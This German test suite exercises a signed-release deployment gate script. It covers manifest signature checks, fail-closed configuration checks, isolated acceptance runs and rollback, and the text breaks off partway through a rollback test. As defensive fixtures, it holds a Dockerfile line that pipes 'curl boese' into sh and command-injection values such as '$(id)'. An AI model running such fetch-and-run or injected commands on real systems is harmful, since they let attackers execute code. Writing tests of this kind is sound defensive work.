/* ==========================================================================
   E-DEPLOY-1 FREIGABETOR (tor/tor.sh) — gegen Attrappen für docker und den Schalter.
   Echte Signaturprüfung mit ssh-keygen und Testschlüsseln, die nur in diesem Lauf entstehen.
   Angriffsfälle aus dem Bedrohungsmodell (docs/acc45/E-DEPLOY-1-ENTWURF-2026-12-07.md, U5/U6/U10/U11/U13)
   und Mutationsbelege: Jede zentrale Prüfung wird einzeln entfernt; der zugehörige Angriff muss dann
   durchgehen. So ist belegt, dass genau diese Prüfung ihn abwehrt.
   ========================================================================== */

import { describe, it, expect, beforeEach, afterEach } from "vitest";
import { spawnSync, execFileSync } from "node:child_process";
import { mkdtempSync, mkdirSync, readFileSync, writeFileSync, rmSync, existsSync, cpSync, chmodSync, symlinkSync, readdirSync } from "node:fs";
import { createHash } from "node:crypto";
import { tmpdir } from "node:os";
import path from "node:path";
import { fileURLToPath } from "node:url";

const REPO = path.resolve(path.dirname(fileURLToPath(import.meta.url)), "..");
const QUELLE_TOR = path.join(REPO, "tor");
const SSH_KEYGEN = ["/usr/bin/ssh-keygen", "/bin/ssh-keygen"].find((p) => existsSync(p));
const LINUX = process.platform === "linux" && !!SSH_KEYGEN;

const C1 = "1".repeat(40), C2 = "2".repeat(40);
const NAMENSRAUM = "centric-tor-freigabe";

let t, tor, eingang, zustand, stub;

const schreibe = (p, inhalt, modus = 0o644) => { mkdirSync(path.dirname(p), { recursive: true }); writeFileSync(p, inhalt); chmodSync(p, modus); };
const lies = (p) => readFileSync(p, "utf8");
const sha = (b) => createHash("sha256").update(b).digest("hex");
const aufrufe = () => (existsSync(path.join(stub, "aufrufe.log")) ? lies(path.join(stub, "aufrufe.log")) : "");
const schalterAufrufe = () => (existsSync(path.join(stub, "schalter.log")) ? lies(path.join(stub, "schalter.log")) : "");
const protokoll = () => lies(path.join(zustand, "protokoll.log"));
const nummer = () => lies(path.join(zustand, "letzte-nummer")).trim();

const bash = (x) => x.replaceAll("@{", "${");

/* docker-Attrappe: Bau schreibt eine aus Commit+Quelle abgeleitete ID samt Labels nach bilder/<hex>. */
const DOCKER = bash(String.raw`#!/bin/bash
z="@STUB@"
printf '%s\n' "docker $*" >>"$z/aufrufe.log"
f() { [[ -f "$z/$1" ]]; }
case "$1" in
  build)
    shift; iid="" rev="" q="" df="" kontext="@{@: -1}"
    while (($#)); do case "$1" in
      --iidfile) iid="$2"; shift ;; -f) df="$2"; shift ;;
      --label) case "$2" in org.opencontainers.image.revision=*) rev="@{2#*=}" ;; de.centric.tor.quelle=*) q="@{2#*=}" ;; esac; shift ;;
    esac; shift; done
    f bau_fehler && exit 1
    [[ -f "$kontext/server.mjs" ]] || exit 1
    printf '%s\n' "df=$df" >>"$z/bau.log"
    h="$(printf '%s %s' "$rev" "$q" | sha256sum | cut -c1-64)"
    f bau_id && h="$(cat "$z/bau_id")"
    mkdir -p "$z/bilder"; printf 'sha256:%s %s %s\n' "$h" "$rev" "$q" >"$z/bilder/$h"
    printf 'sha256:%s' "$h" >"$iid" ;;
  image)
    ref="@{@: -1}"; d="$z/bilder/@{ref#sha256:}"; [[ -f "$d" ]] || exit 1; cat "$d" ;;
  run) f run_fehler && exit 1; printf '%s\n' "$*" >"$z/run.log" ;;
  logs) f nie_bereit || echo "CENTRIC läuft auf Port 3000" ;;
  exec) cat >/dev/null; f smoke_fehler && exit 1; echo SMOKE OK ;;
  inspect) case "$*" in *'{{.Image}}'*) cat "$z/laeuft" 2>/dev/null ;; *RestartCount*) echo "true 0" ;; *) echo true ;; esac ;;
  rm) ;;
  *) exit 1 ;;
esac
`);
const SCHALTER = bash(String.raw`#!/bin/bash
z="@STUB@"
{ printf 'ARGS %s\n' "$*"; env | LC_ALL=C sort | sed 's/^/ENV /'; } >>"$z/schalter.log"
[[ -f "$z/signal" ]] && { kill -TERM $PPID; kill -HUP $PPID; kill -INT $PPID; sleep 0.3; }
c=0; [[ -f "$z/schalter_code" ]] && c="$(cat "$z/schalter_code")"
[[ "$c" == 0 || "$c" == 3 ]] && printf '%s' "$CENTRIC_BILD_ID" >"$z/laeuft"
exit "$c"
`);

const schalterPfad = () => path.join(tor, "schalter/vps-deploy.sh");
function konfig(extra = {}) {
  const k = {
    DOCKER: path.join(stub, "docker"), SSH_KEYGEN, SCHALTER: schalterPfad(),
    EINGANG: eingang, ZUSTAND: zustand, VERZ: path.join(t, "app"), SICHERUNG_VERZ: path.join(t, "sich"),
    SICHERUNG_KONFIG: path.join(t, "sich/env"), FREIGABEN: path.join(t, "app/FREIGEGEBENE-IMAGES.md"),
    ANWENDUNG_URL: "https://app.example.test", KONTAKT_MAIL: "info@example.test", PRUEFER: "ssh", SCHLUESSELART: "ssh-ed25519", ...extra,
  };
  schreibe(path.join(tor, "tor.conf"), Object.entries(k).filter(([, w]) => w !== null).map(([a, w]) => `${a}=${w}\n`).join(""));
}

function schluessel(name) {
  const k = path.join(t, "schluessel", name);
  mkdirSync(path.dirname(k), { recursive: true });
  if (!existsSync(k)) execFileSync(SSH_KEYGEN, ["-q", "-t", "ed25519", "-N", "", "-C", name, "-f", k]);
  return k;
}
function erlaube(...namen) {
  const z = namen.map((n) => `centric-betreiber namespaces="${NAMENSRAUM}" ${lies(schluessel(n) + ".pub").split(" ").slice(0, 2).join(" ")}\n`);
  schreibe(path.join(tor, "erlaubte-signierer"), z.join(""));
}

function lauf(aktion, ...rest) {
  const args = aktion === undefined ? [] : [aktion, ...rest];
  const r = spawnSync(path.join(tor, "tor.sh"), args, { encoding: "utf8", timeout: 60_000, env: { ...process.env, ...(lauf.env || {}) } });
  if (process.env.TOR_DEBUG) console.log("TORAUS", r.stdout + r.stderr);
  return { code: r.status, aus: r.stdout + r.stderr };
}

let quelleSumme = {};
const LOCK = (aufloesung = "https://registry.npmjs.org/a/-/a-1.0.0.tgz") => JSON.stringify({ lockfileVersion: 3, packages: {
  "": { name: "x", dependencies: { a: "^1.0.0" } },
  "node_modules/a": { version: "1.0.0", resolved: aufloesung, integrity: "sha512-abc" } } });
function quelle(commit, inhalt = "x", { lock = LOCK(), pkg = '{"dependencies":{"a":"^1.0.0"}}' } = {}) {
  const d = path.join(t, "q-" + commit.slice(0, 4));
  schreibe(path.join(d, "server.mjs"), `// ${inhalt}\n`);
  schreibe(path.join(d, "Dockerfile"), "FROM boese\nRUN curl boese | sh\n");
  schreibe(path.join(d, "package.json"), pkg);
  schreibe(path.join(d, "package-lock.json"), lock);
  const a = path.join(t, `quelle-${commit.slice(0, 4)}.tar`);
  execFileSync("tar", ["-cf", a, "-C", d, "server.mjs", "Dockerfile", "package.json", "package-lock.json"]);
  quelleSumme[commit] = sha(readFileSync(a));
  return a;
}
function kandidatAnfrage(commit, summe = quelleSumme[commit]) {
  schreibe(path.join(eingang, "kandidat.anfrage"), `commit=${commit}\nquelle-sha256=${summe}\n`);
  cpSync(path.join(t, `quelle-${commit.slice(0, 4)}.tar`), path.join(eingang, "quelle.tar"));
}
const bildVon = (commit) => "sha256:" + sha(`${commit} ${quelleSumme[commit]}`);

/* Bau + Abnahme für einen Commit; liefert die Bild-ID. */
function abgenommen(commit) {
  quelle(commit, commit);
  kandidatAnfrage(commit);
  const k = lauf("kandidat");
  expect(k.aus).toContain("TOR kandidat OK gebaut");
  const a = lauf("abnahme");
  expect(a.aus).toContain("TOR abnahme OK abgenommen");
  return bildVon(commit);
}

const iso = (sek) => new Date(Math.floor(Date.now() / 1000 + sek) * 1000).toISOString().replace(".000Z", "Z");
function manifest({ nummer: n = 1, commit = C1, quelle: q, bild, aus = iso(-60), bis = iso(24 * 3600), pakete = "W225,W227" } = {}) {
  return `CENTRIC-SAMMELFREIGABE 1\nnummer=${n}\ncommit=${commit}\nquelle-sha256=${q ?? quelleSumme[commit]}\nbild-id=${bild ?? bildVon(commit)}\nausgestellt=${aus}\ngueltig-bis=${bis}\npakete=${pakete}\n`;
}
function signiere(text, { name = "betreiber", ns = NAMENSRAUM, inhalt } = {}) {
  const m = path.join(t, "m-" + Math.random().toString(36).slice(2));
  writeFileSync(m, text);
  execFileSync(SSH_KEYGEN, ["-q", "-Y", "sign", "-f", schluessel(name), "-n", ns, m]);
  schreibe(path.join(eingang, "freigabe.manifest"), inhalt ?? text);
  schreibe(path.join(eingang, "freigabe.manifest.sig"), readFileSync(m + ".sig"));
}

beforeEach(() => {
  t = mkdtempSync(path.join(tmpdir(), "edeploy1-"));
  tor = path.join(t, "tor"); eingang = path.join(t, "eingang"); zustand = path.join(t, "zustand"); stub = path.join(t, "stub");
  cpSync(QUELLE_TOR, tor, { recursive: true });
  for (const d of [tor, path.join(tor, "lib"), path.join(tor, "pruefung")]) chmodSync(d, 0o755);
  chmodSync(path.join(tor, "tor.sh"), 0o755);
  rmSync(path.join(tor, "tor.conf.beispiel")); rmSync(path.join(tor, "sudoers.beispiel"));
  mkdirSync(eingang, { mode: 0o755 }); mkdirSync(zustand, { mode: 0o700 }); mkdirSync(stub);
  schreibe(path.join(stub, "docker"), DOCKER.replace("@STUB@", stub), 0o755);
  schreibe(schalterPfad(), SCHALTER.replace("@STUB@", stub), 0o755);
  const app = path.join(t, "app");
  schreibe(path.join(app, ".env"), "CENTRIC_PFEFFER=x\n", 0o600);
  schreibe(path.join(app, "compose.override.yml"), "services:\n  centric-dp-web:\n    image: centric-dp:aaaaaaaa\n");
  schreibe(path.join(app, "FREIGEGEBENE-IMAGES.md"), "# Sperren\n");
  mkdirSync(path.join(app, "data")); mkdirSync(path.join(app, "zustand"));
  schreibe(path.join(t, "sich/env"), "CENTRIC_PROD_IMAGE=x\n", 0o600);
  schreibe(path.join(t, "sich/sicherung-ausser-haus.sh"), "exit 0\n", 0o755);
  schreibe(path.join(tor, "sperrliste"), "# leer\n");
  schreibe(path.join(tor, "schluessel-sperre"), "");
  erlaube("betreiber", "ersatz");
  schreibe(path.join(zustand, "letzte-nummer"), "0\n", 0o600);
  konfig();
  quelleSumme = {};
  lauf.env = {};
});
afterEach(() => rmSync(t, { recursive: true, force: true }));

/* Erwartung „nichts ausgeliefert“: kein Schalteraufruf, Nummer unverändert. */
function nichtAusgeliefert(n = "0") {
  expect(schalterAufrufe()).toBe("");
  expect(nummer()).toBe(n);
}

describe.skipIf(!LINUX)("Aufruf und Umgebung", () => {
  it.each([[[]], [["status", "x"]], [["deploy"]], [["ausliefern --force"]], [["STATUS"]], [["ausliefern", "1"]]])("ungültiger Aufruf %j ⇒ 2", (a) => {
    const r = lauf(...a);
    expect(r.code).toBe(2);
    expect(r.aus).toMatch(/^TOR - UNGUELTIG aufruf\n$/);
  });
  it("Umgebung des Aufrufers gilt nicht: DOCKER/PATH aus der Umgebung werden ignoriert", () => {
    lauf.env = { DOCKER: "/bin/false", PATH: "/nirgends", BASH_ENV: "/nirgends/x" };
    const r = lauf("status");
    expect(r.code).toBe(0);
    expect(r.aus).toBe("TOR status OK status nummer=0 kandidat=keiner kandidat-status=- aktiv=keiner sperren=0 unterbrochen=nein\n");
  });
  it("eingeschmuggelte Variable trotz Saubermarke ⇒ 4", () => {
    lauf.env = { TOR_SAUBER: "1", ZUSTAND: "/tmp" };
    expect(lauf("status").code).toBe(4);
  });
  it.each([
    ["unbekannter Schlüssel", () => konfig({ BOESE: "/x" })],
    ["doppelter Schlüssel", () => schreibe(path.join(tor, "tor.conf"), lies(path.join(tor, "tor.conf")) + "PRUEFER=ssh\n")],
    ["fehlender Schlüssel", () => konfig({ SCHALTER: null })],
    ["relativer Pfad", () => konfig({ DOCKER: "stub/docker" })],
    ["Pfad mit ..", () => konfig({ ZUSTAND: zustand + "/../x" })],
    ["anderer Prüfer", () => konfig({ PRUEFER: "keiner" })],
    ["Konfiguration für andere schreibbar", () => chmodSync(path.join(tor, "tor.conf"), 0o666)],
    ["Tor-Verzeichnis für andere schreibbar", () => chmodSync(tor, 0o777)],
    ["Dockerfile des Tors für andere schreibbar", () => chmodSync(path.join(tor, "Dockerfile"), 0o664)],
    ["Dockerfile des Tors fehlt", () => rmSync(path.join(tor, "Dockerfile"))],
    ["Werkzeug für andere schreibbar", () => chmodSync(schalterPfad(), 0o777)],
    ["Zustand für andere schreibbar", () => chmodSync(zustand, 0o777)],
    ["Sperrliste fehlt", () => rmSync(path.join(tor, "sperrliste"))],
    ["Sperrliste mit unbekannter Zeile", () => schreibe(path.join(tor, "sperrliste"), "commit 123\n")],
    ["Nummernstand unlesbar", () => schreibe(path.join(zustand, "letzte-nummer"), "07\n", 0o600)],
  ])("fail-closed: %s ⇒ 4, keine Wirkung", (_n, vorher) => {
    vorher();
    const r = lauf("status");
    expect(r.code).toBe(4);
    expect(r.aus).toMatch(/^TOR status FEHLER [a-z-]+\n$/);
    expect(aufrufe()).toBe("");
  });
  it("Sperre: läuft schon ein Aufruf, wird abgelehnt", () => {
    const r = spawnSync("flock", [path.join(zustand, ".sperre"), "bash", "-c", `"${path.join(tor, "tor.sh")}" status`], { encoding: "utf8" });
    expect(r.stdout).toBe("TOR status ABGELEHNT sperre\n");
  });
});

describe.skipIf(!LINUX)("kandidat (Stufe A): Bau nur mit dem Dockerfile des Tors", () => {
  it("baut aus dem geprüften Archiv, mit Dockerfile und Labels des Tors, ohne Archiv-Dockerfile", () => {
    quelle(C1);
    kandidatAnfrage(C1);
    const r = lauf("kandidat");
    expect(r.code).toBe(0);
    expect(r.aus).toBe(`TOR kandidat OK gebaut commit=${C1} quelle=${quelleSumme[C1]} bild=${bildVon(C1)}\n`);
    expect(lies(path.join(stub, "bau.log"))).toBe(`df=${path.join(tor, "Dockerfile")}\n`);
    const a = aufrufe();
    expect(a).toContain(`--label org.opencontainers.image.revision=${C1} --label de.centric.tor.quelle=${quelleSumme[C1]}`);
    expect(a).toContain("--build-arg VITE_ANWENDUNG_URL=https://app.example.test");
    expect(a).not.toMatch(/--secret|--ssh|--network host|--allow/);
    expect(lies(path.join(zustand, "kandidaten", bildVon(C1).slice(7)))).toBe(
      `commit=${C1}\nquelle-sha256=${quelleSumme[C1]}\nbild-id=${bildVon(C1)}\nstatus=gebaut\n`);
    expect(existsSync(path.join(zustand, "quellen", quelleSumme[C1] + ".tar"))).toBe(true);
    expect(readdirSync(zustand).filter((n) => n.startsWith("arbeit."))).toEqual([]);
  });
  it("Prüfsumme passt nicht (Archiv nach der Anfrage getauscht) ⇒ abgelehnt, kein Bau", () => {
    quelle(C1); kandidatAnfrage(C1);
    quelle(C2, "anders"); cpSync(path.join(t, `quelle-${C2.slice(0, 4)}.tar`), path.join(eingang, "quelle.tar"));
    const r = lauf("kandidat");
    expect(r.code).toBe(3);
    expect(r.aus).toBe(`TOR kandidat ABGELEHNT pruefsumme commit=${C1}\n`);
    expect(aufrufe()).not.toContain("build");
  });
  it.each([
    ["Anfrage mit Zusatzzeile", () => schreibe(path.join(eingang, "kandidat.anfrage"), lies(path.join(eingang, "kandidat.anfrage")) + "dockerfile=eigen\n")],
    ["Anfrage mit CRLF", () => schreibe(path.join(eingang, "kandidat.anfrage"), lies(path.join(eingang, "kandidat.anfrage")).replace(/\n/g, "\r\n"))],
    ["Anfrage mit Befehl", () => schreibe(path.join(eingang, "kandidat.anfrage"), `commit=$(id)\nquelle-sha256=${"a".repeat(64)}\n`)],
  ])("%s ⇒ 2, kein Bau, keine Eingabe im Protokoll", (_n, vorher) => {
    quelle(C1); kandidatAnfrage(C1); vorher();
    const r = lauf("kandidat");
    expect(r.code).toBe(2);
    expect(aufrufe()).toBe("");
    expect(protokoll() + r.aus).not.toMatch(/id\)|dockerfile=eigen/);
  });
  it("Archiv als Verweis auf eine fremde Datei ⇒ abgelehnt", () => {
    quelle(C1); kandidatAnfrage(C1);
    rmSync(path.join(eingang, "quelle.tar"));
    symlinkSync(path.join(t, `quelle-${C1.slice(0, 4)}.tar`), path.join(eingang, "quelle.tar"));
    expect(lauf("kandidat").aus).toBe("TOR kandidat UNGUELTIG eingang\n");
    expect(aufrufe()).toBe("");
  });
  it("gesperrter Commit oder gesperrte Quelle ⇒ kein Bau", () => {
    quelle(C1); kandidatAnfrage(C1);
    schreibe(path.join(tor, "sperrliste"), `commit ${C1}\n`);
    expect(lauf("kandidat").code).toBe(3);
    schreibe(path.join(tor, "sperrliste"), `quelle ${quelleSumme[C1]}\n`);
    expect(lauf("kandidat").code).toBe(3);
    expect(aufrufe()).toBe("");
  });
  it("Bau scheitert ⇒ 5, kein Kandidat", () => {
    quelle(C1); kandidatAnfrage(C1); schreibe(path.join(stub, "bau_fehler"), "");
    expect(lauf("kandidat").code).toBe(5);
    expect(readdirSync(path.join(zustand, "kandidaten"))).toEqual([]);
  });
});

describe.skipIf(!LINUX)("abnahme (Stufe A): isoliert, ohne Netz, Wegwerf-Geheimnisse", () => {
  it("startet mit festen, gehärteten Parametern und markiert den Kandidaten", () => {
    const b = abgenommen(C1);
    const run = lies(path.join(stub, "run.log"));
    for (const p of ["--network none", "--read-only", "--cap-drop ALL", "--security-opt no-new-privileges:true", "--user 1000:1000", "--pids-limit 512"]) {
      expect(run).toContain(p);
    }
    expect(run).not.toMatch(/--privileged|--network (host|bridge|proxy)|docker\.sock|\/app\/\.env/);
    expect(run.trim().endsWith(b)).toBe(true);
    expect(lies(path.join(zustand, "kandidaten", b.slice(7)))).toContain("status=abgenommen");
    expect(aufrufe()).toMatch(/docker rm -f centric-tor-abnahme\n$/);
  });
  it.each([["smoke_fehler", "smoke"], ["nie_bereit", "start"], ["run_fehler", "start"]])("%s ⇒ 5, bleibt „gebaut“", (datei, grund) => {
    quelle(C1); kandidatAnfrage(C1); lauf("kandidat");
    schreibe(path.join(stub, datei), "");
    if (datei === "nie_bereit") schreibe(path.join(stub, "docker"), DOCKER.replace("@STUB@", stub).replace('*) echo true ;;', '*) echo false ;;'), 0o755);
    const r = lauf("abnahme");
    expect(r.code).toBe(5);
    expect(r.aus).toContain(`GESCHEITERT ${grund}`);
    expect(lies(path.join(zustand, "kandidaten", bildVon(C1).slice(7)))).toContain("status=gebaut");
  });
  it("ohne Kandidat ⇒ abgelehnt", () => {
    expect(lauf("abnahme").aus).toBe("TOR abnahme ABGELEHNT kandidat\n");
  });
});

describe.skipIf(!LINUX)("ausliefern (Stufe C): signierte Sammelfreigabe", () => {
  it("gültige Freigabe: Schalter genau einmal mit genau diesem Bild, Nummer verbraucht, Protokoll", () => {
    const b = abgenommen(C1);
    signiere(manifest({ nummer: 7 }));
    const r = lauf("ausliefern");
    expect(r.aus).toBe(`TOR ausliefern OK ausgeliefert nummer=7 bild=${b}\n`);
    expect(r.code).toBe(0);
    const s = schalterAufrufe();
    expect(s.match(/^ARGS /gm)).toHaveLength(1);
    expect(s).toContain(`ARGS ${C1} ${quelleSumme[C1]} --ausfuehren`);
    expect(s).toContain(`ENV CENTRIC_BILD_ID=${b}\n`);
    expect(s).toContain(`ENV CENTRIC_COMPOSE=${path.join(tor, "compose.yml")}\n`);
    expect(s).toContain(`ENV CENTRIC_QUELLARCHIV=${path.join(zustand, "quellen", quelleSumme[C1] + ".tar")}\n`);
    expect(s).not.toContain("CENTRIC_TOR_RUECKWEG");
    expect(nummer()).toBe("7");
    expect(lies(path.join(zustand, "verlauf"))).toMatch(new RegExp(`^ausgeliefert 7 ${C1} ${quelleSumme[C1]} ${b} \\d{8}T\\d{6}Z\\n$`));
    expect(protokoll()).toMatch(/VERBRAUCHT nummer nummer=7 .* pakete=W225,W227/);
    expect(lauf("status").aus).toContain(`aktiv=${C1}`);
  });
  it("auch der Ersatzschlüssel gilt", () => {
    abgenommen(C1);
    signiere(manifest(), { name: "ersatz" });
    expect(lauf("ausliefern").code).toBe(0);
  });

  /* Angriffe: jeder einzeln, jeweils ohne Schalteraufruf und ohne verbrauchte Nummer. */
  const ANGRIFFE = {
    "ohne Signatur": () => { schreibe(path.join(eingang, "freigabe.manifest"), manifest()); },
    "Signatur eines fremden Schlüssels": () => signiere(manifest(), { name: "agent" }),
    "falscher Namensraum (Signatur für Git/anderen Zweck)": () => signiere(manifest(), { ns: "git" }),
    "nach dem Signieren geändert (anderes Bild)": () => signiere(manifest(), { inhalt: manifest({ bild: "sha256:" + "e".repeat(64) }) }),
    "nach dem Signieren geändert (Frist verlängert)": () => signiere(manifest(), { inhalt: manifest({ bis: iso(70 * 3600) }) }),
    "Schlüssel gesperrt": () => { signiere(manifest()); cpSync(schluessel("betreiber") + ".pub", path.join(tor, "schluessel-sperre")); },
    "Schlüsselsperre fehlt": () => { signiere(manifest()); rmSync(path.join(tor, "schluessel-sperre")); },
    "Schlüssel ohne Hardwarebindung, wo sk verlangt": () => { signiere(manifest()); konfig({ SCHLUESSELART: "sk-ssh-ed25519@openssh.com" }); },
    "Platzhalter-Prinzipal in der Schlüsselliste": () => {
      signiere(manifest());
      schreibe(path.join(tor, "erlaubte-signierer"), lies(path.join(tor, "erlaubte-signierer")).replace(/^centric-betreiber/m, "*"));
    },
    "abgelaufen": () => signiere(manifest({ aus: iso(-3 * 3600), bis: iso(-60) })),
    "länger als 72 h gültig": () => signiere(manifest({ aus: iso(-60), bis: iso(72 * 3600) })),
    "in der Zukunft ausgestellt": () => signiere(manifest({ aus: iso(3600), bis: iso(7200) })),
    "unmögliches Datum": () => signiere(manifest({ bis: "2026-02-30T00:00:00Z" })),
    "Nummer nicht größer (Downgrade/alte Freigabe)": () => { schreibe(path.join(zustand, "letzte-nummer"), "5\n", 0o600); signiere(manifest({ nummer: 5 })); },
    "Nummer mit führender Null": () => signiere(manifest({ nummer: "01" })),
    "Commit gesperrt": () => { signiere(manifest()); schreibe(path.join(tor, "sperrliste"), `commit ${C1}\n`); },
    "Quelle gesperrt": () => { signiere(manifest()); schreibe(path.join(tor, "sperrliste"), `quelle ${quelleSumme[C1]}\n`); },
    "Bild gesperrt": () => { signiere(manifest()); schreibe(path.join(tor, "sperrliste"), `bild ${bildVon(C1)}\n`); },
    "Bild nicht vom Tor gebaut (signiert, aber kein Kandidat)": () => signiere(manifest({ bild: "sha256:" + "f".repeat(64) })),
    "Kandidat mit anderer Quelle": () => signiere(manifest({ quelle: "d".repeat(64) })),
    "Kandidat nicht abgenommen": () => {
      signiere(manifest());
      const f = path.join(zustand, "kandidaten", bildVon(C1).slice(7));
      schreibe(f, lies(f).replace("abgenommen", "gebaut"), 0o600);
    },
    "lokales Bild mit fremden Labels (Bild ausgetauscht)": () => {
      signiere(manifest());
      schreibe(path.join(stub, "bilder", bildVon(C1).slice(7)), `${bildVon(C1)} ${C2} ${quelleSumme[C1]}\n`);
    },
    "lokales Bild fehlt": () => { signiere(manifest()); rmSync(path.join(stub, "bilder", bildVon(C1).slice(7))); },
    "Zusatzzeile": () => { const m = manifest() + "dockerfile=eigen\n"; signiere(m); },
    "doppelter Schlüssel statt pakete": () => { const m = manifest().replace(/pakete=.*\n/, `commit=${C2}\n`); signiere(m); },
    "CRLF": () => signiere(manifest().replace(/\n/g, "\r\n")),
    "ohne Zeilenende am Schluss": () => signiere(manifest().slice(0, -1)),
    "Leerzeichen am Zeilenende": () => signiere(manifest().replace("\nquelle-sha256", " \nquelle-sha256")),
    "Pakete mit Befehl": () => signiere(manifest({ pakete: "W1;$(id)" })),
    "Manifest als Verweis": () => {
      signiere(manifest());
      const echt = path.join(t, "echt.manifest");
      cpSync(path.join(eingang, "freigabe.manifest"), echt);
      rmSync(path.join(eingang, "freigabe.manifest"));
      symlinkSync(echt, path.join(eingang, "freigabe.manifest"));
    },
    "übergroßes Manifest": () => { signiere(manifest()); schreibe(path.join(eingang, "freigabe.manifest"), "x".repeat(5000)); },
    "Signaturdatei ist kein SSH-Signaturblock": () => { signiere(manifest()); schreibe(path.join(eingang, "freigabe.manifest.sig"), "gut\n"); },
  };
  /* Erwarteter Grund je Angriff: abgewehrt an der dafür vorgesehenen Stelle, nicht zufällig später. */
  const GRUND = {
    "ohne Signatur": "UNGUELTIG eingang",
    "Signatur eines fremden Schlüssels": "ABGELEHNT signatur",
    "falscher Namensraum (Signatur für Git/anderen Zweck)": "ABGELEHNT signatur",
    "nach dem Signieren geändert (anderes Bild)": "ABGELEHNT signatur",
    "nach dem Signieren geändert (Frist verlängert)": "ABGELEHNT signatur",
    "Schlüssel gesperrt": "ABGELEHNT signatur",
    "Schlüsselsperre fehlt": "ABGELEHNT signatur",
    "Schlüssel ohne Hardwarebindung, wo sk verlangt": "ABGELEHNT signatur",
    "Platzhalter-Prinzipal in der Schlüsselliste": "ABGELEHNT signatur",
    "abgelaufen": "ABGELEHNT frist",
    "länger als 72 h gültig": "ABGELEHNT frist",
    "in der Zukunft ausgestellt": "ABGELEHNT frist",
    "unmögliches Datum": "ABGELEHNT frist",
    "Nummer nicht größer (Downgrade/alte Freigabe)": "ABGELEHNT nummer",
    "Nummer mit führender Null": "UNGUELTIG format",
    "Commit gesperrt": "ABGELEHNT gesperrt",
    "Quelle gesperrt": "ABGELEHNT gesperrt",
    "Bild gesperrt": "ABGELEHNT gesperrt",
    "Bild nicht vom Tor gebaut (signiert, aber kein Kandidat)": "ABGELEHNT kandidat",
    "Kandidat mit anderer Quelle": "ABGELEHNT kandidat",
    "Kandidat nicht abgenommen": "ABGELEHNT abnahme",
    "lokales Bild mit fremden Labels (Bild ausgetauscht)": "ABGELEHNT bild",
    "lokales Bild fehlt": "ABGELEHNT bild",
    "Zusatzzeile": "UNGUELTIG format",
    "doppelter Schlüssel statt pakete": "UNGUELTIG format",
    "CRLF": "UNGUELTIG format",
    "ohne Zeilenende am Schluss": "UNGUELTIG format",
    "Leerzeichen am Zeilenende": "UNGUELTIG format",
    "Pakete mit Befehl": "UNGUELTIG format",
    "Manifest als Verweis": "UNGUELTIG eingang",
    "übergroßes Manifest": "UNGUELTIG eingang",
    "Signaturdatei ist kein SSH-Signaturblock": "ABGELEHNT signatur",
  };
  it.each(Object.keys(ANGRIFFE))("Angriff: %s ⇒ abgelehnt, nichts ausgeliefert", (name) => {
    abgenommen(C1);
    ANGRIFFE[name]();
    const vorNummer = nummer();
    const r = lauf("ausliefern");
    expect([2, 3, 4]).toContain(r.code);
    expect(r.aus.trim().split(" ").slice(2, 4).join(" ")).toBe(GRUND[name]);
    expect(r.aus).toMatch(/^TOR ausliefern (UNGUELTIG|ABGELEHNT|FEHLER) [a-z-]+( [a-z-]+=[0-9a-z:]+)*\n$/);
    nichtAusgeliefert(vorNummer);
    expect(protokoll()).not.toMatch(/\$\(id\)|dockerfile=eigen|\r/);
  });

  it("Wiederholung derselben Freigabe ⇒ abgelehnt (einmalig)", () => {
    abgenommen(C1);
    signiere(manifest({ nummer: 1 }));
    expect(lauf("ausliefern").code).toBe(0);
    const r = lauf("ausliefern");
    expect(r.aus).toBe("TOR ausliefern ABGELEHNT nummer nummer=1 letzte=1\n");
    expect(schalterAufrufe().match(/^ARGS /gm)).toHaveLength(1);
  });
  it("schon ausgelieferter Commit mit neuer Nummer ⇒ abgelehnt (kein Zurückspielen ohne Rückweg)", () => {
    abgenommen(C1);
    signiere(manifest({ nummer: 1 }));
    expect(lauf("ausliefern").code).toBe(0);
    signiere(manifest({ nummer: 2 }));
    expect(lauf("ausliefern").aus).toBe("TOR ausliefern ABGELEHNT verwendet nummer=2\n");
    expect(nummer()).toBe("1");
  });
  it.each([["1", 5, "schalter-1"], ["4", 5, "schalter-4"], ["8", 8, "schalter-8"], ["2", 8, "schalter-2"]])(
    "Schalter endet mit %s ⇒ Tor %s, Nummer trotzdem verbraucht, nicht als ausgeliefert vermerkt", (code, torCode, grund) => {
      abgenommen(C1);
      schreibe(path.join(stub, "schalter_code"), code);
      signiere(manifest({ nummer: 3 }));
      const r = lauf("ausliefern");
      expect(r.code).toBe(torCode);
      expect(r.aus).toContain(grund);
      expect(nummer()).toBe("3");
      expect(existsSync(path.join(zustand, "verlauf"))).toBe(false);
    });
  it("Schalter endet mit 3 (Sicherung danach offen) ⇒ ausgeliefert mit Nacharbeit", () => {
    abgenommen(C1);
    schreibe(path.join(stub, "schalter_code"), "3");
    signiere(manifest());
    expect(lauf("ausliefern").aus).toContain("OK ausgeliefert-nacharbeit");
    expect(lies(path.join(zustand, "verlauf"))).toMatch(/^ausgeliefert 1 /);
  });
  it("manipulierter Verlauf ⇒ fail-closed", () => {
    abgenommen(C1);
    schreibe(path.join(zustand, "verlauf"), "ausgeliefert 1 boese\n", 0o600);
    signiere(manifest());
    expect(lauf("ausliefern").code).toBe(4);
    nichtAusgeliefert();
  });
  it("Ausgabe und Protokoll enthalten keine Werkzeugausgaben", () => {
    abgenommen(C1);
    schreibe(schalterPfad(), `#!/bin/bash\necho GEHEIMWERT-aus-dem-schalter; exit 1\n`, 0o755);
    signiere(manifest());
    const r = lauf("ausliefern");
    expect(r.aus + protokoll()).not.toContain("GEHEIMWERT");
  });
});

describe.skipIf(!LINUX)("rueckweg (Stufe A): nur auf den unmittelbar vorigen Stand, höchstens einmal", () => {
  function zweiAuslieferungen() {
    const b1 = abgenommen(C1);
    signiere(manifest({ nummer: 1, commit: C1 }));
    expect(lauf("ausliefern").code).toBe(0);
    const b2 = abgenommen(C2);
    signiere(manifest({ nummer: 2, commit: C2 }));
    expect(lauf("ausliefern").code).toBe(0);
    return [b1, b2];
  }
  it("ohne vorigen Stand ⇒ abgelehnt", () => {
    expect(lauf("rueckweg").aus).toBe("TOR rueckweg ABGELEHNT kein-voriger\n");
    expect(schalterAufrufe()).toBe("");
  });
  it("geht genau auf den vorigen Stand, danach kein zweiter Rückweg", () => {
    const [b1] = zweiAuslieferungen();
    const r = lauf("rueckweg");
    expect(r.aus).toBe(`TOR rueckweg OK zurueck commit=${C1} bild=${b1}\n`);
    const letzter = schalterAufrufe().split(/^ARGS /m).at(-1);
    expect(letzter).toContain(`${C1} ${quelleSumme[C1]} --ausfuehren`);
    expect(letzter).toContain(`ENV CENTRIC_BILD_ID=${b1}\n`);
